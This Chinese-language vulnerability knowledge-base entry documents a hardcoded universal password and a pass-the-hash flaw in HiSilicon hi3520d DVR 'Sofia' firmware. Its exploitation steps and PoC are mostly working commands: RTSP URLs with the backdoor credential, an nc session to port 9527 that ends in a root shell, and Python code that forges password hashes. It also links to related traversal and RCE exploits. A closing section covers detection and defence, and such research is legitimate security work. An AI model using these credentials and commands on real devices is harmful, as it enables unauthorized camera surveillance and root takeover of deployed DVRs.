---
id: iot-hisilicon-dvr-sofia-hardcoded-password-i0to5wv9
title: HiSilicon hi3520d DVR「Sofia」固件硬编码通用密码 I0TO5Wv9：任意用户名直登 Web/RTSP/9527 控制台，存储哈希也可直接当口令
type: scenario
domain: iot
path: iot
technique: hisilicon-sofia-hardcoded-password-hash-as-password
tags:
- iot
- dvr
- hisilicon
- firmware
- backdoor
- hardcoded-password
- auth-bypass
- rtsp
- console
- password-hash
- reverse-engineering
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1334
  verified_at: '2026-12-16T21:44:39+08:00'
  notes: 已对照原文全文与图片核对：sub_2D857C 认证函数、I0TO5Wv9 通用密码、tlJwpbo6 空密码哈希（已本地复算 sofia_hash("")=="tlJwpbo6"）、sub_3DD5E4 哈希算法与 /mnt/mtd/Config/Account1 路径均与原文一致；原文无受影响版本与 CVE 编号，未设 affected_versions。
url: /docs/iot/iot-hisilicon-dvr-sofia-hardcoded-password-i0to5wv9/
draft: false
kb_aliases:
- HiSilicon DVR 后门密码
- Sofia 通用密码 I0TO5Wv9
- I0TO5Wv9
- Hi3520d DVR 认证绕过
- tlJwpbo6
- sofia_hash
- 密码哈希当口令
- Sofia 认证函数 sub_2D857C
---

## 一句话结论

HiSilicon hi3520d 平台 DVR/NVR 的 Sofia 固件在应用认证函数 `sub_2D857C` 中写死了通用密码 `I0TO5Wv9`：任意用户名（含 admin）配该密码即可登录 Web、RTSP 与 9527/tcp 控制台；同一认证还接受存储的密码哈希直接当口令（如空密码哈希 `tlJwpbo6`），等于把“重放哈希”变成绕过后门。

## 原理

- **硬编码后门比对**：用 IDAPython 取“引用 `Users` 字符串的函数”与“引用 `Password` 字符串的函数”的交集，唯一命中 `sub_2D857C`，快速分析确认它就是认证函数：在读取配置中用户密码哈希做校验之前，先把提交的明文密码与硬编码字符串 `I0TO5Wv9` 比较，命中即直接授予认证。因此无论用户通过 Web 设了多强的密码，任何账户名 + `I0TO5Wv9` 都能以该身份（如 admin）登录。
- **接受哈希当密码（pass-the-hash）**：认证函数在某些情况下不只接受明文密码，还接受“已经哈希过的值”作为口令。原文实测 `password=tlJwpbo6`（空密码的哈希）和 `password=` 一样能打开 admin 的 RTSP 流；配置 `/mnt/mtd/Config/Account1` 里存的就是这种 8 字符哈希，泄露后可直接提交。
- **sofia_hash 自定义哈希（`sub_3DD5E4`）**：对密码做 MD5，取摘要前 16 字节，每两字节求和后对 `0x3e`(62) 取模，再映射为 `0-9 / A-Z / a-z` 的 8 字符（见 PoC）。拿到哈希可离线爆破对应密码，也可算出任意密码的哈希用于伪造。
- **影响面**：该 hi3520d + Sofia 固件被大量品牌 OEM 使用（原文称同一硬件/固件家族的多品牌设备几乎同样受影响），后门密码是通杀凭据而非单台设备问题。

## 触发条件

- 目标为 HiSilicon hi3520d SoC 的 DVR/NVR（运行 Sofia 固件，80/tcp 常为 `uc-httpd 1.0.0`，另有 554/tcp RTSP、9527/tcp 应用控制台）。
- 攻击者能访问 80、554、9527 中任一接口（设备常把 80/tcp 映射到公网）。
- 不需要事先知道任何用户密码；默认 admin 空口令的设备更直接（`password=` 即可取流）。

## 利用步骤

1. 识别目标：80/tcp 响应头 `Server: uc-httpd 1.0.0`，554/tcp 为 RTSP（LuxVision/Vacron 风格 rtspd），9527/tcp 为未知应用控制台。
2. 用通用密码取 RTSP 流：`rtsp://<ip>:554/user=admin&password=I0TO5Wv9&channel=1&stream=0.sdp`。
3. 或连 9527/tcp 应用控制台，输入任意应用用户名（如 admin）+ `I0TO5Wv9` 登录，再执行 `shell` 得 root shell。
4. 或直接访问 80/tcp Web 登录页，任意用户名 + `I0TO5Wv9`。
5. 哈希当口令：把 `password=` 换成 `tlJwpbo6`（空密码哈希），或换从配置/目录遍历读到的任意账户哈希，同样可过认证。

## PoC

```
# 1) 通用后门密码打开 RTSP 流
cvlc 'rtsp://192.168.88.127:554/user=admin&password=I0TO5Wv9&channel=1&stream=0.sdp'

# 2) 空密码哈希直接当口令（与空密码等效）
cvlc 'rtsp://192.168.88.127:554/user=admin&password=tlJwpbo6&channel=1&stream=0.sdp'

# 3) 9527 应用控制台：任意应用账号 + 通用密码
nc 192.168.88.127 9527
# username:admin
# password:I0TO5Wv9
# login(admin, ******, Console, address:)
# admin$ shell
```

```python
import hashlib

def sofia_hash(msg):                      # 8 字符哈希，字符集 [0-9A-Za-z]
    d = hashlib.md5(msg.encode()).digest()
    out = ""
    for i in range(8):
        n = (d[2 * i] + d[2 * i + 1]) % 0x3e
        if n > 9:
            n += 55 if n <= 35 else 61    # 10..35 -> 'A'..'Z'，36..61 -> 'a'..'z'
        else:
            n += 0x30                     # 0..9 -> '0'..'9'
        out += chr(n)
    return out

# sofia_hash("") == "tlJwpbo6"（原文：空密码的哈希）
```

## 变体与关联

- 变体：认证函数同时接受明文与哈希，等于可对配置中读到的任意用户哈希做“哈希原样重放”；`sofia_hash` 可离线算出任意候选密码的哈希用于爆破或伪造。
- 关联：[[iot-hisilicon-dvr-9527-console-any-account-root-shell]]（同一控制台的提权面）、[[iot-hisilicon-dvr-uc-httpd-directory-traversal-arbitrary-read]]（可读 `/mnt/mtd/Config/Account1` 拿哈希、`/etc/passwd` 拿 root 哈希）、[[iot-hisilicon-dvr-telnet-hardcoded-root-des-hash-xc3511]]（另一条硬编码 root 凭据）。
- 拿到的认证身份可衔接 [[iot-hisilicon-dvr-uc-httpd-get-path-stack-overflow-arm-shellcode]] 的未授权 RCE 与 9527 控制台 root shell。

## 检测与防御

- 检测：80/554/9527 上出现固定密码 `I0TO5Wv9`、或形如 8 字符 `[0-9A-Za-z]` 哈希被填进 `password=` 的请求；同一来源用不同用户名配相同密码登录；固件中搜索硬编码字符串 `I0TO5Wv9`。
- 防御：删除认证函数中的硬编码后门比对分支；认证只接受“明文经加盐慢哈希后的比对结果”，禁止把存储哈希本身当口令提交；不同接口统一强制改密与最小权限。厂商无补丁，实际处置为网络隔离/替换设备。
